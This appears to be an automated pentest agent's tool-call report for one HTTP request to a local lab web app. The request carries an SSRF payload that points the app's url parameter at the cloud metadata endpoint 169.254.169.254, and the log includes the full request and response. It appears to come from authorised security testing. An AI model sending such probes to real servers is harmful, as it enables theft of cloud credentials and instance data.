# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssrf_cloud_metadata_probe
- **Call ID**: 3EeSTXMmnB40Fo4mzQlyg9raTxP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=http://169.254.169.254/latest/meta-data/
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_url.php)
[info] request packet (237 bytes):
GET /sku_url.php?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 156ns, connect: 198.453µs, server: 22.586257ms, total: 23.124333ms
[info] response: HTTP/1.1 200 OK (body size: 453)
[info] request packet [size:237] saved to /home/djx/yakit-projects/temp/http-request-233205950.txt
[info] response packet [size:651] saved to /home/djx/yakit-projects/temp/http-response-2378705248.txt
[info] response packet (651 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 01:45:50 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 453

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
    

</body>
</html>

``````````

## STDERR

(empty)
